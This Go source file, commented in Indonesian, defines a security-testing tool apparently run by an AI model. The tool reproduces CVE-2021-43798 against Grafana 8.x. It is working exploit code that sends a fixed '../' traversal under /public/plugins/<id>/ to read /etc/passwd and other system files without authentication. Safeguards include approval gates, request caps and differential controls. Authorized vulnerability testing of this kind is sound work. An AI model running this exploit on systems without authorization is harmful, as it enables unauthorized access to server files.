package tools

// grafana_path_traversal — reproduksi CVE-2021-43798 (Grafana 8.x:
// path traversal pada rute plugin publik → pembacaan file arbitrer tanpa
// autentikasi) pada URL milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Serangan ini TIDAK punya payload: hanya path traversal TETAP
//     (`../` × 13) pada rute `/public/plugins/<id>/`. TIDAK ADA perintah,
//     kredensial, atau file yang direlay model.
//   - Dua korpus DIBANGUN tool: id plugin well-known (alertlist, graph,
//     table, text, pluginlist) dan file sistem well-known (/etc/passwd,
//     /etc/os-release, /etc/hosts, /etc/hostname). Model hanya memilih
//     target; tidak ada jalur memilih file arbitrer — bukan relay file,
//     dan bukan pembacaan `.env`/kunci rahasia.
//   - Konfirmasi diferensial berlapis per file:
//       1. baseline `/public/plugins/<id>/plugin.json` harus 200 dan
//          JSON-nya menyebut id plugin itu — membuktikan rute penyaji
//          plugin memang ada (dan target memang Grafana);
//       2. kontrol: traversal ke `/etc/agent1337-<token>.nope` harus
//          TIDAK menghasilkan signature file apa pun — membuktikan
//          respons bergantung pada path yang diminta, bukan konten statis;
//       3. traversal ke file korpus harus 200 dan isinya cocok dengan
//          signature file tersebut (bukan halaman error/HTML/JSON);
//       4. verifikasi: file yang sama dibaca lewat id plugin KEDUA
//          (titik masuk berbeda, mekanisme sama) dan isinya harus
//          identik; kontrol diulang dan harus tetap tertutup.
//     Baseline plugin.json yang tidak ada di semua id korpus berarti rute
//     plugin tidak tersedia → bukan target ini, TIDAK diklaim.
//   - Signature file sengaja KUAT (lihat grafanaFiles); halaman 404
//     `{"message":"Plugin file not found"}`, SPA shell Grafana, dan body
//     yang meng-echo path tidak lolos.
//   - Versi Grafana TIDAK diklaim dari perilaku traversal; yang
//     dilaporkan adalah perilaku teramati. Fingerprint `/api/health`
//     hanya indikator tambahan.
//   - Cap request keras per target; preview ≤ 500 karakter.
//
// Rentang rentan: 8.0.0–8.0.6, 8.1.0–8.1.7, 8.2.0–8.2.6 (fixed 8.0.7 /
// 8.1.8 / 8.2.7), plus 8.3.0 (fixed 8.3.1). Publikasi 0day Desember 2021.

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// grafanaMaxReqPerTarget: anggaran request per target. Biaya pass
	// penuh yang DIJAMIN muat (TestGrafanaCapCoversFullPass menjaga
	// sinkron):
	//
	//	baseline plugin.json (maks 3 id dicoba)          ≤ 3
	//	kontrol traversal (path tidak ada)                 = 1
	//	sapuan file korpus (maks 4)                        = 4
	//	verifikasi (id plugin kedua, atau re-read)         ≤ 2
	//	kontrol ulang                                      = 1
	//	--------------------------------------------------------
	//	total                                             ≤ 11
	//
	// Cap 16 menyisakan ruang kepala. Sapuan berhenti pada hit pertama;
	// urutan tetap (slice) → deterministik.
	grafanaMaxReqPerTarget = 16

	grafanaPreviewLen = 500

	// grafanaTraversalDepth: jumlah `../` TETAP, sama dengan advisory.
	// Komponen di atas root di-clamp, jadi kedalaman berlebih aman dan
	// tetap mencakup instalasi dengan plugin yang lebih dalam.
	grafanaTraversalDepth = 13

	// grafanaMaxContentBytes: isi file yang disimpan/dikutip dipotong.
	grafanaMaxContentBytes = 8192

	// grafanaPluginPrefix: rute penyaji plugin statis tempat traversal
	// dimulai.
	grafanaPluginPrefix = "/public/plugins/"

	// grafanaControlName: nama file yang DIJAMIN tidak ada, dipakai
	// sebagai kontrol negatif per-run (token acak).
	grafanaControlName = "agent1337-"
)

// grafanaPluginIDs: id plugin bawaan Grafana 8.x. Urutan tetap
// (determinisme). Id pertama yang baseline-nya valid menjadi titik masuk
// utama; id berikutnya dipakai untuk verifikasi.
var grafanaPluginIDs = []string{"alertlist", "graph", "table", "text", "pluginlist"}

// grafanaFile satu file well-known yang boleh dibaca tool. Urutan tetap
// (determinisme). Signature sengaja KUAT: halaman error/HTML/JSON tidak
// boleh lolos.
type grafanaFile struct {
	path  string // path absolut di server
	label string
	sig   func(string) bool
}

var grafanaFiles = []grafanaFile{
	{path: "/etc/passwd", label: "passwd", sig: func(s string) bool {
		return strings.Contains(s, "root:") && strings.Contains(s, ":0:0:")
	}},
	{path: "/etc/os-release", label: "os-release", sig: func(s string) bool {
		return strings.Contains(s, "PRETTY_NAME=") ||
			(strings.Contains(s, "ID=") && strings.Contains(s, "VERSION"))
	}},
	{path: "/etc/hosts", label: "hosts", sig: func(s string) bool {
		return strings.Contains(s, "localhost") &&
			(strings.Contains(s, "127.0.0.1") || strings.Contains(s, "::1"))
	}},
	{path: "/etc/hostname", label: "hostname", sig: func(s string) bool {
		// hostname: SATU token RFC1123-ish — spasi/tag/HTML menandakan
		// bukan hostname. Token polos saja tidak cukup ("Forbidden" juga
		// token polos), jadi bentuknya harus khas hostname: FQDN
		// ber-titik, atau hostname kontainer (hex, mis. 12 karakter ID
		// docker).
		t := strings.TrimSpace(s)
		if t == "" || len(t) > 253 || strings.ContainsAny(t, " \t<>:;'\"=") {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			ok := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '.' || c == '-'
			if !ok {
				return false
			}
		}
		if strings.Contains(t, ".") {
			return true
		}
		if len(t) < 6 {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			if !(c >= '0' && c <= '9' || c >= 'a' && c <= 'f') {
				return false
			}
		}
		return true
	}},
}

// grafanaProbe satu respons GET yang sudah dipotong.
type grafanaProbe struct {
	status int
	body   string
}

// grafanaGet GET dengan anggaran request. Redirect TIDAK diikuti: tool
// tidak boleh "mengikuti" server ke alamat lain.
func grafanaGet(ctx context.Context, c *vulnClient, rawurl string, used *int, cap int) (grafanaProbe, error) {
	if *used >= cap {
		return grafanaProbe{}, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return grafanaProbe{}, err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return grafanaProbe{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return grafanaProbe{status: resp.StatusCode, body: string(body)}, nil
}

// grafanaOrigin: skema+host dari target. Rute plugin selalu relatif ke
// root, jadi path target diabaikan (didokumentasikan di Description).
func grafanaOrigin(rawurl string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil || u.Host == "" {
		return "", fmt.Errorf("URL tidak valid")
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return "", fmt.Errorf("skema harus http atau https")
	}
	return scheme + "://" + u.Host, nil
}

// grafanaPluginURL: baseline plugin.json pada rute plugin statis.
func grafanaPluginURL(origin, plugin string) string {
	return origin + grafanaPluginPrefix + plugin + "/plugin.json"
}

// grafanaTraversalURL: rute traversal TETAP dari folder plugin menuju
// path absolut file. `..` sengaja tidak dibersihkan — justru itu
// payload-nya.
func grafanaTraversalURL(origin, plugin, filePath string) string {
	up := strings.Repeat("../", grafanaTraversalDepth)
	return origin + grafanaPluginPrefix + plugin + "/" + up + strings.TrimPrefix(filePath, "/")
}

// grafanaPluginBaseline memastikan baseline benar-benar plugin.json milik
// id tersebut, bukan halaman generik/SPA yang kebetulan 200.
//
// json.Unmarshal bersifat all-or-nothing: bila body bukan JSON valid,
// meta tetap bernilai nol, sehingga pemeriksaan id+name di bawah sudah
// menolaknya. Tidak ada cabang error terpisah karena cabang itu tidak
// akan pernah mengubah hasil — dan gerbang yang tidak bisa dibedakan
// tidak bisa diuji.
func grafanaPluginBaseline(status int, body, plugin string) bool {
	if status != http.StatusOK {
		return false
	}
	var meta struct {
		ID   string `json:"id"`
		Name string `json:"name"`
	}
	if json.Unmarshal([]byte(body), &meta) != nil {
		return false
	}
	return strings.EqualFold(meta.ID, plugin) && meta.Name != ""
}

// grafanaFileContent: body → isi file yang lolos signature. Satu gerbang
// untuk semua jalur supaya definisi FP satu sumber.
//
// Body yang dimulai `<` atau `{` bukan isi file korpus: itu halaman HTML
// (SPA shell / soft-404) atau objek JSON error. Ditolak lebih dulu supaya
// signature tidak pernah dinilai pada dokumen yang salah bentuk.
func grafanaFileContent(body string, f grafanaFile) (string, bool) {
	t := strings.TrimSpace(body)
	if t == "" || strings.HasPrefix(t, "<") || strings.HasPrefix(t, "{") {
		return "", false
	}
	if len(t) > grafanaMaxContentBytes {
		t = t[:grafanaMaxContentBytes]
	}
	if !f.sig(t) {
		return "", false
	}
	return t, true
}

// grafanaSignatureAny: apakah body cocok dengan signature file korpus
// mana pun. Dipakai kontrol negatif: path yang tidak ada tidak boleh
// menghasilkan isi file apa pun.
func grafanaSignatureAny(body string) bool {
	for _, f := range grafanaFiles {
		if _, ok := grafanaFileContent(body, f); ok {
			return true
		}
	}
	return false
}

// grafanaPreview membersihkan kutipan isi file untuk laporan.
func grafanaPreview(content string) string {
	return exploitPrintable(content, grafanaPreviewLen)
}

// GrafanaPathTraversal membuat tool `grafana_path_traversal`.
func GrafanaPathTraversal() *registry.Tool {
	return &registry.Tool{
		Name:        "grafana_path_traversal",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "file_read"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce CVE-2021-43798 (Grafana 8.x public plugin route path traversal) on user-approved sites: a fixed 13-level ../ sequence under /public/plugins/<id>/ makes affected Grafana versions (8.0.0-8.0.6, 8.1.0-8.1.7, 8.2.0-8.2.6, 8.3.0) return files outside the plugin directory without authentication. The tool reads only a fixed corpus of well-known system files (/etc/passwd, /etc/os-release, /etc/hosts, /etc/hostname) using a fixed list of bundled plugin ids — there is no payload, no command, no credential, and no way for the model to name a file; it chooses only the target. Confirmation is differential: /public/plugins/<id>/plugin.json must return 200 with that plugin's own id, a control traversal to a random nonexistent path must return no file content, the traversal must return 200 content matching that file's signature, and a second plugin id must return byte-identical content with the control still closed. A target whose plugin route is absent is not claimed. Version is not claimed from traversal behaviour. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Grafana base URL(s), http(s)://host[:port] (user-defined targets only); any path component is ignored because the plugin route is root-relative; may reference a previous task with task:<task_id>"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(10000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runGrafanaPathTraversal,
	}
}

// grafanaResult satu baris artifact grafana_path_traversal.jsonl.
type grafanaResult struct {
	Target         string `json:"target"`
	State          string `json:"state,omitempty"` // confirmed | none
	File           string `json:"file,omitempty"`
	Plugin         string `json:"plugin,omitempty"`
	VerifyPlugin   string `json:"verify_plugin,omitempty"`
	BaselineStatus int    `json:"baseline_status,omitempty"`
	ControlStatus  int    `json:"control_status,omitempty"`
	ReadStatus     int    `json:"read_status,omitempty"`
	VerifyStatus   int    `json:"verify_status,omitempty"`
	Preview        string `json:"preview,omitempty"`
	Requests       int    `json:"requests"`
	Note           string `json:"note,omitempty"`
}

type grafanaOutcome struct {
	result   grafanaResult
	rows     []registry.Row
	counters map[string]int64
}

func runGrafanaPathTraversal(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 10000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []grafanaResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := grafanaOne(ctx, client, target)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed traversal plugin Grafana @ %s (%s lewat plugin %s)",
				oc.result.Target, oc.result.File, oc.result.Plugin))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada traversal plugin Grafana yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: path traversal TETAP (../ × 13) pada rute /public/plugins/<id>/ — tidak ada payload, perintah, atau kredensial",
		"dua korpus TETAP: id plugin bawaan Grafana dan well-known system files; model hanya memilih target",
		fmt.Sprintf("konfirmasi diferensial: baseline plugin.json harus 200 ber-id cocok, kontrol path-tidak-ada harus tanpa isi file, traversal harus 200 + signature, verifikasi lewat id plugin kedua harus identik; cap keras %d request/target, %d target", grafanaMaxReqPerTarget, exploitMaxTargets),
		"target tanpa rute plugin (baseline bukan plugin.json milik id itu) tidak diklaim sebagai CVE-2021-43798",
		"tool tidak mengubah state target dan tidak membaca file aplikasi/rahasia (.env, grafana.ini, kunci, dsb.)",
		"versi Grafana tidak diklaim dari perilaku traversal — rentang rentan 8.0.0-8.0.6, 8.1.0-8.1.7, 8.2.0-8.2.6, 8.3.0; fixed 8.0.7 / 8.1.8 / 8.2.7 / 8.3.1",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "grafana_path_traversal.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis grafana_path_traversal.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "grafana_path_traversal.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "grafana_path_traversal", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// grafanaOne memproses satu target: cari id plugin ber-baseline valid,
// kontrol negatif, lalu sapuan korpus file dengan verifikasi lewat titik
// masuk kedua. Deterministik: urutan id plugin dan file tetap.
func grafanaOne(ctx context.Context, c *vulnClient, target string) grafanaOutcome {
	oc := grafanaOutcome{counters: map[string]int64{}}
	oc.result = grafanaResult{Target: target}
	used := 0
	finish := func() grafanaOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) grafanaOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	origin, err := grafanaOrigin(target)
	if err != nil {
		return fail("URL target tidak valid: " + err.Error())
	}

	// (1) Cari id plugin dengan baseline valid. Maks tiga percobaan:
	// cukup untuk membuktikan rute plugin ada tanpa menghabiskan anggaran
	// bila target bukan Grafana.
	primary := ""
	baseline := grafanaProbe{}
	for _, id := range grafanaPluginIDs {
		if used >= grafanaMaxReqPerTarget {
			break
		}
		p, perr := grafanaGet(ctx, c, grafanaPluginURL(origin, id), &used, grafanaMaxReqPerTarget)
		if perr != nil {
			if perr == errExploitBudget {
				break
			}
			continue
		}
		if grafanaPluginBaseline(p.status, p.body, id) {
			primary = id
			baseline = p
			break
		}
	}
	if primary == "" {
		oc.result.State = "none"
		note("rute /public/plugins/<id>/plugin.json tidak tersedia untuk id korpus — bukan Grafana dengan rute plugin ini, atau path diubah")
		return finish()
	}
	oc.counters["plugin_baseline"]++
	oc.result.Plugin = primary
	oc.result.BaselineStatus = baseline.status

	// (2) Kontrol negatif: file yang DIJAMIN tidak ada. Bila traversal
	// mengembalikan isi file untuk path acak ini, respons tidak
	// bergantung pada path → mekanisme lain, bukan traversal.
	controlPath := "/etc/" + grafanaControlName + exploitToken() + ".nope"
	control, cerr := grafanaGet(ctx, c, grafanaTraversalURL(origin, primary, controlPath), &used, grafanaMaxReqPerTarget)
	if cerr != nil {
		if cerr == errExploitBudget {
			note("anggaran request habis sebelum kontrol dikirim")
			return finish()
		}
		note("kontrol negatif tidak dapat diambil (target mati/timeout?)")
		oc.result.State = "none"
		return finish()
	}
	oc.result.ControlStatus = control.status
	if grafanaSignatureAny(control.body) {
		oc.counters["control_leak"]++
		oc.result.State = "none"
		note("kontrol path-tidak-ada mengembalikan isi file — respons tidak bergantung pada path, bukan traversal")
		return finish()
	}
	oc.counters["control_closed"]++

	// (3) Sapuan korpus file. Berhenti pada hit pertama (urutan tetap).
	for _, f := range grafanaFiles {
		if ctx.Err() != nil {
			break
		}
		if used >= grafanaMaxReqPerTarget {
			note("anggaran request habis sebelum sapuan selesai — cakupan terbatas")
			break
		}
		read, rerr := grafanaGet(ctx, c, grafanaTraversalURL(origin, primary, f.path), &used, grafanaMaxReqPerTarget)
		if rerr != nil {
			if rerr == errExploitBudget {
				break
			}
			continue
		}
		content, ok := grafanaFileContent(read.body, f)
		if read.status != http.StatusOK || !ok {
			continue
		}
		oc.counters["traversal_hits"]++

		// (4) Verifikasi lewat titik masuk KEDUA: id plugin lain, file
		// yang sama. Isi harus identik. Bila id kedua tidak menyajikan
		// file, jatuh ke re-read pada id utama — tetap harus identik.
		verifyID := grafanaNextPlugin(primary)
		verify, verr := grafanaGet(ctx, c, grafanaTraversalURL(origin, verifyID, f.path), &used, grafanaMaxReqPerTarget)
		verified := false
		if verr == nil && verify.status == http.StatusOK {
			if vcontent, vok := grafanaFileContent(verify.body, f); vok && vcontent == content {
				verified = true
				oc.result.VerifyPlugin = verifyID
				oc.result.VerifyStatus = verify.status
			}
		}
		if !verified {
			if verr != nil && verr == errExploitBudget {
				oc.counters["unverified_hits"]++
				note("anggaran request habis sebelum verifikasi — hit tidak dilaporkan")
				break
			}
			re, rerr2 := grafanaGet(ctx, c, grafanaTraversalURL(origin, primary, f.path), &used, grafanaMaxReqPerTarget)
			if rerr2 == nil && re.status == http.StatusOK {
				if rcontent, rok := grafanaFileContent(re.body, f); rok && rcontent == content {
					verified = true
					oc.result.VerifyPlugin = primary
					oc.result.VerifyStatus = re.status
				}
			}
		}
		if !verified {
			oc.counters["unverified_hits"]++
			note("hit traversal tidak tereproduksi dengan isi identik — tidak dilaporkan")
			continue
		}

		// Kontrol diulang setelah hit: gate harus tetap tertutup.
		recontrol, rcerr := grafanaGet(ctx, c, grafanaTraversalURL(origin, primary, controlPath), &used, grafanaMaxReqPerTarget)
		if rcerr != nil || grafanaSignatureAny(recontrol.body) {
			oc.counters["unverified_hits"]++
			note("kontrol ulang ikut terbuka — mekanisme tidak konsisten, tidak dilaporkan")
			continue
		}

		oc.result.State = "confirmed"
		oc.result.File = f.path
		oc.result.ReadStatus = read.status
		oc.result.Preview = grafanaPreview(content)
		oc.counters["confirmed"]++
		oc.counters["file_read"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("Grafana: %s terbaca tanpa autentikasi lewat traversal plugin %s (verifikasi lewat %s)",
				f.path, primary, oc.result.VerifyPlugin)),
			Extra: extraJSON(map[string]any{
				"file":            f.path,
				"plugin":          primary,
				"verify_plugin":   oc.result.VerifyPlugin,
				"baseline_status": baseline.status,
				"control_status":  control.status,
				"read_status":     read.status,
				"verify_status":   oc.result.VerifyStatus,
			}),
		})
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "file_read",
			Detail: sanitizeDetail(fmt.Sprintf("%s: %s", f.path, oc.result.Preview)),
			Extra:  extraJSON(map[string]any{"file": f.path, "label": f.label, "preview": oc.result.Preview}),
		})
		return finish()
	}

	if oc.result.State == "" {
		oc.result.State = "none"
		if oc.counters["traversal_hits"] > 0 {
			// Semua hit gagal verifikasi; pesan sudah ditambahkan.
		} else {
			oc.counters["patched"]++
			note("rute plugin ada tetapi traversal tidak mengembalikan isi file — target tampak sudah dipatch (>= 8.0.7 / 8.1.8 / 8.2.7 / 8.3.1)")
		}
	}
	return finish()
}

// grafanaNextPlugin: id plugin berikutnya dalam korpus (membungkus).
// Dipakai sebagai titik masuk kedua saat verifikasi.
func grafanaNextPlugin(primary string) string {
	for i, id := range grafanaPluginIDs {
		if id == primary {
			return grafanaPluginIDs[(i+1)%len(grafanaPluginIDs)]
		}
	}
	return grafanaPluginIDs[0]
}
